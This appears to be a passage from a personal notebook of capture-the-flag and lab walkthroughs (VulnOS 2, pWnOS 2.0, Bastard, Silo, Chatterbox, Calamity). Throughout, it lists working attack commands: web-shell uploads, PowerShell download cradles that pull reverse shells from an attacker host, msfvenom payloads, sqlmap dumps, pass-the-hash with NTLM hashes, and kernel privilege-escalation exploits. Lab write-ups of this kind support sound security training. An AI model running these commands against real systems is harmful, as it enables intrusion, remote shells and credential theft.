OS and Service detection performed. Please report any incorrect results at
https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 30.78 seconds
root@kali:/var/mail#



When there is nothing to look for in the web, try the below :

 1. Source code

## Page 514

2. curl -v -X OPTIONS http://192.168.110.146 on all of the directories you
    think it will show what is allowed - this might give ideas of what we can
    do




 3.




The use of the below I can upload files using curl :
curl -d "" -X PUT http://192.168.110.146/test/lices1.txt

https://www.smeegesec.com/2014/10/detecting-and-exploiting-http-put-
method.html


https://ec.haxx.se/http-put.html

curl -i -X PUT -H “Content-Type: text/plain; charset=utf-8” -d
“/root/Desktop/meterpreter.php”
http://172.28.128.3:8585/uploads/meterpreter.php

## Page 515

So the above method works using curl but I could not get it to run for some reason :( maybe an
santax issue

The use of the meterperter was used : msf auxiliary(scanner/http/http_put)

This easily uploads a file to the server that accepts PUT :




Once we got shell its enumeration time :

Look at the kernal .cron jobs , getuid bad program running as root




VulnsOS 2
19 June 2018
13:07

## Page 516

After some enumeration ther website : 172.20.10.11/jabc -- > is running drupal 7 which is
vulnerable to :

msf exploit(unix/webapp/drupal_drupalgeddon2) >


So we can get that get a shell , make sure you update your metesploit


After investigating on the drupal page I saw a login page under Documentation which is has hidden
text which points to directory / jabcd0cs
to a opendocman version 1.2.7 so after some looking around it is vulnerble sql injection, I could not
get the sqlinjection to work munaually but used it in the sqlmap and it worked very good.

http://[host]/ajax_udf.php?q=1&add_value=odm_user%20UNION%20SELECT%201,v
ersion%28%29,3,4,5,6,7,8,9

Exploit page : https://www.exploit-db.com/exploits/32075/

Our injection point is ; http://[host]/ajax_udf.php?q=1&add_value=odm_user




The use of sqlmap commands

 sqlmap --url                                                                    To list the
 "http://172.20.10.11/jabcd0cs/ajax_udf.php?q=1&add_value=odm_user" "--          databases
 dbs"

 sqlmap --url                                                                    After displaying all
 "http://172.20.10.11/jabcd0cs/ajax_udf.php?q=1&add_value=odm_user" -D           of the databases,
 jabcd0cs --dump                                                                 we got the pass



[*] drupal7
[*] information_schema
[*] jabcd0cs
[*] mysql
[*] performance_schema
[*] phpmyadmin


So after the use of above list

## Page 517

Cracked the md5 hash : webmin1980

Then logged in using SSH

After enumerating I have noticed that the kernel is running

root@VulnOSv2:/root# uname -a
Linux VulnOSv2 3.13.0-24-generic #47-Ubuntu SMP Fri May 2 23:31:42 UTC 2014 i686 i686 i686
GNU/Linux
root@VulnOSv2:/root#


It is vulnerable to such exploit : https://www.exploit-db.com/exploits/37292/


After using the exploit we got root:

## Page 518

pWnOS v2.0
Sunday, June 24, 2018
2:03 PM
b374k.php / wso.php was used to get backdoor

The use of the port 443 was helpful!

## Page 519

Always check the directories : /var/www
/var
/home
/tmp
Look for mysql_connect or similar!
http://10.10.10.100/

The web site is running php 5.3.5
Apache/2.2.17 (Ubuntu)


After looking at the /blog it shows to be loads of doc also a /config folder

The website is running simple php blog 0.4.0 --> need to look for exploits
based on that

So we can view the comments we made in the view .. What can I do ? The
format is not just simple text maybe a php web shell ?? Try it later

http://10.10.10.100/blog/content/11/05/entry110509-
191340/comments/comment180429-172422.txt

So after looking around there is a perl script for the simple php blog 0.4.0
This will create a backdoor using the creds in the / config/password.txt
And it will login and upload a web shell into to
http://10.10.10.100/blog/images/

The exploit : https://www.exploit-db.com/exploits/1191/
Usage : perl 1991.pl http://10.10.10.100/blog -e 1


//Then access the shell using :

http://10.10.10.100/blog/images/cmd.php?cmd=whoami


//time to get shell -- using php backdoor ( lazy and lux way)

We can upload a php backdoor

## Page 520

wget http://10.10.10.128:443/b374k.php

After uploading backdoor only port 443 works so we managed to get a shell
back using

Wso.php

http://10.10.10.100/blog/images/cmd.php?cmd=wget%20http://10.10.10.128
:443/wso.php

Access :

http://10.10.10.100/blog/images/wso.php

-> network - > bind perl back port 443 to me.

//shell time done , enumeration

## Page 521

Cannot connect to the mysql data


www-data@web:/tmp$ uname -mrs
uname -mrs
Linux 2.6.38-8-server x86_64
www-data@web:/tmp$


//OS

www-data@web:/tmp$ lsb_release -a
lsb_release -a
No LSB modules are available.
Distributor ID:     Ubuntu
Description:     Ubuntu 11.04
Release:      11.04
Codename:        natty
www-data@web:/tmp$

So after some research I came across linux kernel "

Linux Kernel 2.6.22 < 3.9 - 'Dirty COW'
From <https://www.exploit-db.com/exploits/40839/>


So after running it I ssh into the box as user "firefart" with password "behnam"
Then quickly ran " echo 0 > /proc/sys/vm/dirty_writeback_centisecs " --> this
will stabilise the machine from crashing by ran on the ssh session by the
firefart user.

I am currently root :)

## Page 522

Bastard
28 June 2018
21:03




mpleted NSE at 16:02, 6.10s elapsed
Initiating NSE at 16:02
Completed NSE at 16:02, 0.00s elapsed
Nmap scan report for 10.10.10.9
Host is up (0.038s latency).
Not shown: 997 filtered ports
PORT STATE SERVICE VERSION
80/tcp open http Microsoft IIS httpd 7.5

## Page 523

|_http-favicon: Unknown favicon MD5:
CF2445DCB53A031C02F9B57E2199BC03
|_http-generator: Drupal 7 (http://drupal.org)
| http-methods:
| Supported Methods: OPTIONS TRACE GET HEAD POST
|_ Potentially risky methods: TRACE
| http-robots.txt: 36 disallowed entries (15 shown)
| /includes/ /misc/ /modules/ /profiles/ /scripts/
| /themes/ /CHANGELOG.txt /cron.php /INSTALL.mysql.txt
| /INSTALL.pgsql.txt /INSTALL.sqlite.txt /install.php /INSTALL.txt
|_/LICENSE.txt /MAINTAINERS.txt
|_http-server-header: Microsoft-IIS/7.5
|_http-title: Welcome to 10.10.10.9 | 10.10.10.9
135/tcp open msrpc Microsoft Windows RPC
49154/tcp open msrpc Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least
1 op

The machine is a windows 8 running IIS 7.5 but running php

//enumeration

/rest : Services Endpoint "rest_endpoint" has been setup successfully.
/xmlrpc.php XML-RPC server accepts POST requests only.



So a list of urls in the robots was tested against the website and it replied back
with bunch or replies = durpal is running 7 .54



=====================================================
//CHANGELOG.txt (Status: 200)
//INSTALL.mysql.txt (Status: 200)
//INSTALL.pgsql.txt (Status: 200)
//UPGRADE.txt (Status: 200)
//MAINTAINERS.txt (Status: 200)
//INSTALL.txt (Status: 200)
//INSTALL.sqlite.txt (Status: 200)
//LICENSE.txt (Status: 200)

## Page 524

//?q=user/login/ (Status: 200)
//?q=user/password/ (Status: 200)
//user/login/ (Status: 200)
//user/register/ (Status: 200)
//user/password/ (Status: 200)
//?q=user/register/ (Status: 200)
//filter/tips/ (Status: 200)
//xmlrpc.php (Status: 200)
//install.php (Status: 200)
//?q=filter/tips/ (Status: 200)
//?q=comment/reply/ (Status: 200)

The use of the github drugongolden2 gets you shell then downloaded a
meterepreter .exe and got my self a reverse shell .

Todnwload : copy \\10.10.14.11\\ROPNOP\shell.exe

https://github.com/dreadlocked/Drupalgeddon2

//privilege escalation

:\>systeminfo
systeminfo


Host Name:               BASTARD
OS Name:                 Microsoft Windows Server 2008 R2 Datacenter
OS Version:              6.1.7600 N/A Build 7600
OS Manufacturer:            Microsoft Corporation
OS Configuration:          Standalone Server
OS Build Type:            Multiprocessor Free
Registered Owner:           Windows User
Registered Organization:
Product ID:          00496-001-0001283-84782
Original Install Date:     18/3/2017, 7:04:46
System Boot Time:           25/6/2018, 11:40:01
System Manufacturer:          VMware, Inc.
System Model:              VMware Virtual Platform
System Type:              x64-based PC
Processor(s):            2 Processor(s) Installed.

## Page 525

[01]: AMD64 Family 23 Model 1 Stepping 2 AuthenticAMD ~1996 Mhz
                 [02]: AMD64 Family 23 Model 1 Stepping 2 AuthenticAMD ~1996 Mhz
BIOS Version:            Phoenix Technologies LTD 6.00, 5/4/2016
Windows Directory:          C:\Windows
System Directory:         C:\Windows\system32
Boot Device:          \Device\HarddiskVolume1
System Locale:           el;Greek
Input Locale:         en-us;English (United States)
Time Zone:            (UTC+02:00) Athens, Bucharest, Istanbul
Total Physical Memory:         2.048 MB
Available Physical Memory: 1.519 MB
Virtual Memory: Max Size: 4.095 MB
Virtual Memory: Available: 3.540 MB
Virtual Memory: In Use: 555 MB
Page File Location(s):     C:\pagefile.sys
Domain:              HTB
Logon Server:            N/A
Hotfix(s):          N/A
Network Card(s):          1 NIC(s) Installed.
                 [01]: Intel(R) PRO/1000 MT Network Connection
                    Connection Name: Local Area Connection
                    DHCP Enabled: No
                    IP address(es)
                    [01]: 10.10.10.9


C:\>

https://github.com/PowerShellMafia/PowerSploit

https://github.com/rasta-mouse/Sherlock
]


Note :



copy \\10.10.14.11\\ROPNOP\Sherlock\Sherlick.ps1




/root/Documents/Sherlock/Sherlick.ps1

## Page 526

windows_recon.bat




windows-privesc-check2.exe




always do powerup and sherlock ps scripts for windows...




ms16_032_secondary logon_handle_privesc
meterpreter > getuid
Server username: NT AUTHORITY\IUSR
meterpreter >

So we cannot run powershell so I am going to run this command instead to get
powershell back



.EXAMPLE
PS > Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.9 -Port 4444

//didn’t work due to the bypass bit
powershell -ep Bypass -nop -noexit "IEX(New-Object
Net.webClient).downloadString('http://10.10.14.9:8000/Invoke-PowerShellTcp.ps1')"


//worked

//run the below and it will get a file from the shell folder which will connect
back on powershell

## Page 527

powershell "IEX(New-Object
Net.webClient).downloadString('http://10.10.14.9:8000/Invoke-
PowerShellTcp.ps1')"

// need a python on port 8000
//nc on the correct port

//once within the powershell we need to get powerip and sherlock

( /root/Documents/HTB/bastard/Sherlock )

IEX(New-Object Net.webClient).downloadString('http://10.10.14.9:6000/PowerUp.ps1')

IEX(New-Object
Net.webClient).downloadString('http://10.10.14.9:6000/Sherlock.ps1')



So after downloading sherlock.ps1

Run :

Find-AllVulns
//it will display the below!


Title : User Mode to Ring (KiTrap0D)
MSBulletin : MS10-015
CVEID : 2010-0232
Link   : https://www.exploit-db.com/exploits/11199/
VulnStatus : Not supported on 64-bit systems

Title : Task Scheduler .XML
MSBulletin : MS10-092
CVEID : 2010-3338, 2010-3888
Link   : https://www.exploit-db.com/exploits/19930/
VulnStatus : Appears Vulnerable

Title : NTUserMessageCall Win32k Kernel Pool Overflow
MSBulletin : MS13-053

## Page 528

CVEID : 2013-1300
Link   : https://www.exploit-db.com/exploits/33213/
VulnStatus : Not supported on 64-bit systems

Title : TrackPopupMenuEx Win32k NULL Page
MSBulletin : MS13-081
CVEID : 2013-3881
Link   : https://www.exploit-db.com/exploits/31576/
VulnStatus : Not supported on 64-bit systems

Title : TrackPopupMenu Win32k Null Pointer Dereference
MSBulletin : MS14-058
CVEID : 2014-4113
Link   : https://www.exploit-db.com/exploits/35101/
VulnStatus : Not Vulnerable

Title : ClientCopyImage Win32k
MSBulletin : MS15-051
CVEID : 2015-1701, 2015-2433
Link   : https://www.exploit-db.com/exploits/37367/
VulnStatus : Appears Vulnerable

Title : Font Driver Buffer Overflow
MSBulletin : MS15-078
CVEID : 2015-2426, 2015-2433
Link   : https://www.exploit-db.com/exploits/38222/
VulnStatus : Not Vulnerable

Title : 'mrxdav.sys' WebDAV
MSBulletin : MS16-016
CVEID : 2016-0051
Link   : https://www.exploit-db.com/exploits/40085/
VulnStatus : Not supported on 64-bit systems

Title : Secondary Logon Handle
MSBulletin : MS16-032
CVEID : 2016-0099
Link   : https://www.exploit-db.com/exploits/39719/
VulnStatus : Appears Vulnerable

## Page 529

Title : Windows Kernel-Mode Drivers EoP
MSBulletin : MS16-034
CVEID : 2016-0093/94/95/96
Link    : https://github.com/SecWiki/windows-kernel-
exploits/tree/master/MS1
       6-034?
VulnStatus : Not Vulnerable

Title : Win32k Elevation of Privilege
MSBulletin : MS16-135
CVEID : 2016-7255
Link    : https://github.com/FuzzySecurity/PSKernel-Primitives/tree/master/S
       ample-Exploits/MS16-135
VulnStatus : Not Vulnerable

Title : Nessus Agent 6.6.2 - 6.10.3
MSBulletin : N/A
CVEID : 2017-7199
Link    : https://aspe1337.blogspot.co.uk/2017/04/writeup-of-cve-2017-
7199.h
       tml
VulnStatus : Not Vulnerable



PS C:\inetpub\drupal-7.54> PS C:\inetpub\drupal-7.54>




Silon
30 June 2018
11:29


ap scan report for 10.10.10.82
Host is up (0.041s latency).
Not shown: 942 closed ports, 46 filtered ports

## Page 530

PORT STATE SERVICE VERSION
80/tcp open http        Microsoft IIS httpd 8.5
| http-methods:
|_ Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/8.5
|_http-title: IIS Windows Server
135/tcp open msrpc         Microsoft Windows RPC
139/tcp open netbios-ssn Microsoft Windows netbios-ssn
445/tcp open microsoft-ds Microsoft Windows Server 2008 R2 - 2012
microsoft-ds
1521/tcp open oracle-tns Oracle TNS listener 11.2.0.2.0 (unauthorized)
49152/tcp open msrpc        Microsoft Windows RPC
49153/tcp open msrpc        Microsoft Windows RPC
49154/tcp open msrpc        Microsoft Windows RPC
49155/tcp open msrpc        Microsoft Windows RPC
49158/tcp open msrpc        Microsoft Windows RPC
49160/tcp open oracle-tns Oracle TNS listener (requires service name)
49161/tcp open msrpc        Microsoft Windows RPC
Aggressive OS guesses: Microsoft Windows Server 2012 (96%), Microsoft
Windows Server 2012 R2 (96%), Microsoft Windows Server 2012 R2 Update 1
(96%), Microsoft Windows 7, Windows Server 2012, or Windows 8.1 Update 1
(96%), Microsoft Windows Vista SP1 (96%), Microsoft Windows Server 2008
SP2 Datacenter Version (94%), Microsoft Windows Server 2008 SP1 (93%),
Microsoft Windows Server 2008 SP2 (93%), Microsoft Windows Server 2008
SP2 or Windows 10 or Xbox One (93%), Microsoft Windows Server 2016 build
10586 (93%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE:
cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -54s, deviation: 0s, median: -54s
| smb-security-mode:
| account_used: guest
| authentication_level: user
| challenge_response: supported
|_ message_signing: supported
|_smbv2-enabled: Server supports SMBv2 protocol

## Page 531

use auxiliary/scanner/oracle/tnspoison_checker -- > to check if its vulnerable
and get the SID number

From <https://www.rapid7.com/db/modules/auxiliary/scanner/oracle/tnspoison_checker>


This is used to check if port 1521 the orcel is vuln and it is!


[+] 10.10.10.82:1521              - 10.10.10.82:1521 Oracle - 'CLREXTPROC' is valid

+] 10.10.10.82:1521              - 10.10.10.82:1521 Oracle - 'XE' is valid

+] 10.10.10.82:1521              - 10.10.10.82:1521 Oracle - 'PLSEXTPROC' is valid

Cannot get the SID _enum to work due to TNS listener being protected -- need
to fix that


After looking around I used odat orel instead of using metasploit.
After installing it the below command is used to brute force the login

//brute force login for the SID found above / try editing the accounts_multiple
txt.

./odat-libc2.5-i686 passwordguesser -s 10.10.10.82 -d XE --accounts-file
accounts/accounts_multiple.txt


//s


//upload a web command line . Pay attention windows equal to /var/www is
"c:\inetpub\wwwroot'


./odat-libc2.5-i686 dbmsxslprocessor -s 10.10.10.82 -d XE -U scott -P tiger --put
'c:\inetpub\wwwroot' 'shellba.aspx' '/usr/share/webshells/aspx/cmdasp.aspx'
--sysdba

## Page 532

//upload reverse shell - would not work

./odat-libc2.5-i686 dbmsxslprocessor -s 10.10.10.82 -d XE -U scott -P tiger --put
'c:\inetpub\wwwroot' 'shellt.exe' '/root/shell1.exe' --sysdba

Access it : http://10.10.10.82/shellba.aspx

I cannnot brute force the login using metasploit so I have used odat
https://github.com/quentinhardy/odat.git

//1st flag, the oracle issue.txt showed a dropbox account with the dmp
attached to it which we download and analyse below.

2018 03:03 PM <DIR>           ..
01/05/2018 11:56 PM                300 Oracle issue.txt
01/04/2018 10:41 PM                32 user.txt


User text : 92ede778a1cc8d27cb6623055c331617
to get the list of the OS :
volatility -f /root/Downloads/SILO-20180105-221806.dmp imageinfo


    Suggested Profile(s) : Win8SP0x64, Win81U1x64, Win2012R2x64_18340,
Win10x64_14393, Win10x64, Win2016x64_14393, Win2012R2x64,
Win2012x64, Win8SP1x64_18340, Win10x64_10586, Win8SP1x64,
Win10x64_15063 (Instantiated with Win10x64_15063)
          AS Layer1 : SkipDuplicatesAMD64PagedMemory (Kernel AS)
          AS Layer2 : WindowsCrashDumpSpace64 (Unnamed AS)
          AS Layer3 : FileAddressSpace (/root/Downloads/SILO-20180105-
221806.dmp)
           PAE type : No PAE
              DTB : 0x1a7000L
             KDBG : 0xf80078520a30L
     Number of Processors : 2
  Image Type (Service Pack) : 0
        KPCR for CPU 0 : 0xfffff8007857b000L
        KPCR for CPU 1 : 0xffffd000207e8000L
      KUSER_SHARED_DATA : 0xfffff78000000000L

## Page 533

Image date and time : 2018-01-05 22:18:07 UTC+0000
   Image local date and time : 2018-01-05 22:18:07 +0000
root@kali:~# volatility -f /root/Downloads/SILO-20180105-221806.
SILO-20180105-221806.dmp SILO-20180105-221806.zip




//the hash cat

root@kali:~# cat hash.txt
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9e730375b7cbcebf
74ae46481e07b0c7:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d
7e0c089c0:::
Phineas:1002:aad3b435b51404eeaad3b435b51404ee:8eacdd67b77749e65d3
b3d5c110b0969:::
root@kali:~#




0xffffc00000619000 -- sam

0xffffc00000028000 -registry machine

So after cracking dump file we got the hashes and used pass the hash t get
command line

pth-winexe -U
HTB/Administrator%aad3b435b51404eeaad3b435b51404ee:9e730375b7cbce
bf74ae46481e07b0c7 //10.10.10.82 cmd

## Page 534

The root.txt

C:\Users\Administrator\Desktop>type root.txt
type root.txt
cd39ea0af657a495e33bc59c7836faf6
C:\Users\Administrator\Desktop>net




Chatterbox
01 July 2018
16:26


PORT STATE SERVICE VERSION
9255/tcp open http AChat chat system httpd
|_http-favicon: Unknown favicon MD5:
0B6115FAE5429FEB9A494BEE6B18ABBE
| http-methods:
|_ Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: AChat
|_http-title: Site doesn't have a title.
9256/tcp open achat AChat chat system

Warning: OSScan results may be unreliable because we could not find at least
1 open and 1 closed port
Device type: general purpose|phone|specialized
Running (JUST GUESSING): Microsoft Windows
8|Phone|2008|8.1|7|Vista|2012 (92%)

## Page 535

OS CPE: cpe:/o:microsoft:windows_8 cpe:/o:microsoft:windows
cpe:/o:microsoft:windows_server_2008:r2 cpe:/o:microsoft:windows_8.1
cpe:/o:microsoft:windows_7 cpe:/o:microsoft:windows_vista::-
cpe:/o:microsoft:windows_vista::sp1 cpe:/o:microsoft:windows_server_2012
Aggressive OS guesses: Microsoft Windows 8.1 Update 1 (92%), Microsoft
Windows Phone 7.5 or 8.0 (92%), Microsoft Windows Server 2008 R2 (91%),
Microsoft Windows Server 2008 R2 or Windows 8.1 (91%), Microsoft Windows
Server 2008 R2 SP1 or Windows 8 (91%), Microsoft Windows 7 (91%),
Microsoft Windows 7 SP1 or Windows Server 2008 R2 (91%), Microsoft
Windows 7 SP1 or Windows Server 2008 SP2 or 2008 R2 SP1 (91%), Microsoft
Windows Vista SP0 or SP1, Windows Server 2008 SP1, or Windows 7 (91%),
Microsoft Windows Embedded Standard 7 (91%)
No exact OS matches for host (test conditions non-ideal).
Uptime guess: 0.004 days (since Sun Jul 1 11:16:52 2018)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=265 (Good luck!)
IP ID Sequence Generation: Incremental

The ports we want :

9255/tcp open http AChat chat system httpd
|_http-favicon: Unknown favicon MD5:
0B6115FAE5429FEB9A494BEE6B18ABBE
| http-methods:
|_ Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: AChat
|_http-title: Site doesn't have a title.
9256/tcp open achat AChat chat system

ORT STATE        SERVICE VERSION
9255/udp open|filtered mon
9256/udp open|filtered unknown
Too many fingerprints match this host to give specific OS details
Network Distance: 2 hops



The use of the below to generate the payload

## Page 536

msfvenom -a x86 --platform Windows -p windows/shell_reverse_tcp
RHOST=10.10.10.74 LHOST=10.10.14.3 LPORT=443 -e x86/unicode_mixed -b
'\x00\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x
90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa0\xa1\
xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0\xb1\xb2\xb3
\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0\xc1\xc2\xc3\xc4\xc
5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd
7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\
xe9\xea\xeb\xec\xed\xee\xef\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\
xfc\xfd\xfe\xff' BufferRegister=EAX -f python

Then use simple NC to catch it!




C:\Windows\system32>systeminfo
systeminfo

Host Name:              CHATTERBOX
OS Name:               Microsoft Windows 7 Professional
OS Version:            6.1.7601 Service Pack 1 Build 7601
OS Manufacturer:           Microsoft Corporation
OS Configuration:         Standalone Workstation
OS Build Type:          Multiprocessor Free
Registered Owner:          Windows User
Registered Organization:
Product ID:            00371-223-0897461-86794
Original Install Date: 12/10/2017, 9:18:19 AM
System Boot Time:          7/1/2018, 3:17:19 PM
System Manufacturer:         VMware, Inc.
System Model:            VMware Virtual Platform
System Type:            X86-based PC
Processor(s):          2 Processor(s) Installed.
                 [01]: x64 Family 23 Model 1 Stepping 2 AuthenticAMD ~1996
Mhz
                 [02]: x64 Family 23 Model 1 Stepping 2 AuthenticAMD ~1996
Mhz

## Page 537

BIOS Version:         Phoenix Technologies LTD 6.00, 4/5/2016
Windows Directory:        C:\Windows
System Directory:        C:\Windows\system32
Boot Device:          \Device\HarddiskVolume1
System Locale:          en-us;English (United States)
Input Locale:        en-us;English (United States)
Time Zone:           (UTC-05:00) Eastern Time (US & Canada)
Total Physical Memory: 2,047 MB
Available Physical Memory: 1,484 MB
Virtual Memory: Max Size: 4,095 MB
Virtual Memory: Available: 3,403 MB
Virtual Memory: In Use: 692 MB
Page File Location(s): C:\pagefile.sys
Domain:             WORKGROUP
Logon Server:          \\CHATTERBOX
Hotfix(s):         208 Hotfix(s) Installed.
               [01]: KB2849697
               [02]: KB2849696
               [03]: KB2841134
               [04]: KB2670838
               [05]: KB2830477
               [06]: KB2592687
               [07]: KB2479943
               [08]: KB2491683
               [09]: KB2506212
               [10]: KB2506928
               [11]: KB2509553
               [12]: KB2532531
               [13]: KB2533552
               [14]: KB2533623
               [15]: KB2534111
               [16]: KB2545698
               [17]: KB2547666
               [18]: KB2552343
               [19]: KB2560656
               [20]: KB2563227
               [21]: KB2564958
               [22]: KB2574819
               [23]: KB2579686
               [24]: KB2585542

## Page 538

[25]: KB2604115
[26]: KB2620704
[27]: KB2621440
[28]: KB2631813
[29]: KB2639308
[30]: KB2640148
[31]: KB2647753
[32]: KB2653956
[33]: KB2654428
[34]: KB2656356
[35]: KB2660075
[36]: KB2667402
[37]: KB2676562
[38]: KB2685811
[39]: KB2685813
[40]: KB2685939
[41]: KB2690533
[42]: KB2698365
[43]: KB2705219
[44]: KB2719857
[45]: KB2726535
[46]: KB2727528
[47]: KB2729094
[48]: KB2731771
[49]: KB2732059
[50]: KB2732487
[51]: KB2736422
[52]: KB2742599
[53]: KB2750841
[54]: KB2758857
[55]: KB2761217
[56]: KB2763523
[57]: KB2770660
[58]: KB2773072
[59]: KB2786081
[60]: KB2799926
[61]: KB2800095
[62]: KB2807986
[63]: KB2808679
[64]: KB2813430

## Page 539

[65]: KB2820331
[66]: KB2834140
[67]: KB2836942
[68]: KB2836943
[69]: KB2840631
[70]: KB2843630
[71]: KB2847927
[72]: KB2852386
[73]: KB2853952
[74]: KB2857650
[75]: KB2861698
[76]: KB2862152
[77]: KB2862330
[78]: KB2862335
[79]: KB2864202
[80]: KB2868038
[81]: KB2871997
[82]: KB2882822
[83]: KB2884256
[84]: KB2888049
[85]: KB2891804
[86]: KB2892074
[87]: KB2893294
[88]: KB2893519
[89]: KB2894844
[90]: KB2900986
[91]: KB2908783
[92]: KB2911501
[93]: KB2912390
[94]: KB2918077
[95]: KB2919469
[96]: KB2923545
[97]: KB2931356
[98]: KB2937610
[99]: KB2943357
[100]: KB2952664
[101]: KB2965788
[102]: KB2966583
[103]: KB2968294
[104]: KB2970228

## Page 540

[105]: KB2972100
[106]: KB2972211
[107]: KB2973112
[108]: KB2973201
[109]: KB2973351
[110]: KB2977292
[111]: KB2978120
[112]: KB2978742
[113]: KB2984972
[114]: KB2984976
[115]: KB2985461
[116]: KB2991963
[117]: KB2992611
[118]: KB3003743
[119]: KB3004361
[120]: KB3004375
[121]: KB3006121
[122]: KB3006137
[123]: KB3010788
[124]: KB3011780
[125]: KB3013531
[126]: KB3019978
[127]: KB3020370
[128]: KB3020388
[129]: KB3021674
[130]: KB3021917
[131]: KB3022777
[132]: KB3023215
[133]: KB3030377
[134]: KB3031432
[135]: KB3035126
[136]: KB3037574
[137]: KB3042058
[138]: KB3045685
[139]: KB3046017
[140]: KB3046269
[141]: KB3054476
[142]: KB3055642
[143]: KB3059317
[144]: KB3060716

## Page 541

[145]: KB3061518
[146]: KB3067903
[147]: KB3068708
[148]: KB3071756
[149]: KB3072305
[150]: KB3074543
[151]: KB3075220
[152]: KB3075226
[153]: KB3076895
[154]: KB3078601
[155]: KB3078667
[156]: KB3080079
[157]: KB3080149
[158]: KB3084135
[159]: KB3086255
[160]: KB3092601
[161]: KB3092627
[162]: KB3093513
[163]: KB3097989
[164]: KB3101722
[165]: KB3102429
[166]: KB3107998
[167]: KB3108371
[168]: KB3108381
[169]: KB3108664
[170]: KB3109103
[171]: KB3109560
[172]: KB3110329
[173]: KB3115858
[174]: KB3118401
[175]: KB3122648
[176]: KB3123479
[177]: KB3126446
[178]: KB3126587
[179]: KB3127220
[180]: KB3133977
[181]: KB3137061
[182]: KB3138378
[183]: KB3138612
[184]: KB3138910

## Page 542

[185]: KB3139398
             [186]: KB3139914
             [187]: KB3140245
             [188]: KB3147071
             [189]: KB3150220
             [190]: KB3150513
             [191]: KB3155178
             [192]: KB3156016
             [193]: KB3156019
             [194]: KB3159398
             [195]: KB3161102
             [196]: KB3161949
             [197]: KB3161958
             [198]: KB3172605
             [199]: KB3177467
             [200]: KB3179573
             [201]: KB3184143
             [202]: KB3185319
             [203]: KB4014596
             [204]: KB4019990
             [205]: KB4040980
             [206]: KB976902
             [207]: KB982018
             [208]: KB4054518
Network Card(s):      1 NIC(s) Installed.
             [01]: Intel(R) PRO/1000 MT Network Connection
                 Connection Name: Local Area Connection
                 DHCP Enabled: No
                 IP address(es)
                 [01]: 10.10.10.74

C:\Windows\system32>




Copy \\10.10.14.3\\ROPNOP\cve-2016-7255.exe

copy \\10.10.14.3\\ROPNOP\SetWindowLongPtr_Exploit.exe
SetWindowLongPtr_Exploit.exe

## Page 543

Rooted :

Aa4beed1c0584445ab463a6747bd06e9

So we ended up running
windows/local/ms14_070_tcpip_ioctl

Once you have a shell you can use metasploit local_exploit_suggestor and
then try the list of exploits that is when .


copy \\10.10.14.13\\ROPNOP\\35936.exe

9255/tcp



Comilibt
04 July 2018
00:45


sekenetodipuoks

skoupidotenekes


skoupidotenekes

sekenetodipuoks

so when we found there is a php vuln coz the day mentioned php and also
remember soon as you see a xss try to iject a php by doing php --><?php
phpinfo();?><!-- in the url or box

//do a pwd and ls

<?php system("ls -l );?>


//used meterpreter to create us a shell and we know uploads folder exist

## Page 544

msfvenom -p php/meterpreter_reverse_tcp LHOST=10.10.14.8 LPORT=555 -f
raw > shell.php


<?php system("wget http://10.10.14.8:200/shell.php -O
/var/www/html/uploads/shell.php");?>


//enumeration


No LSB modules are available.
Distributor ID:     Ubuntu
Description:      Ubuntu 16.04.2 LTS
Release:      16.04
Codename:        xenial
www-data@calamity:/var/www/html$ uname -mrs
uname -mrs
Linux 4.4.0-81-generic i686
www-data@calamity:/var/www/html$


alarmclocks app dontforget.txt intrusions peda recov.wav user.txt
www-data@calamity:/home/xalvas$ cat user.txt
cat user.txt
0790e7be60d5cd7faeeb9ac550762e5e
www-data@calamity:/home/xalvas
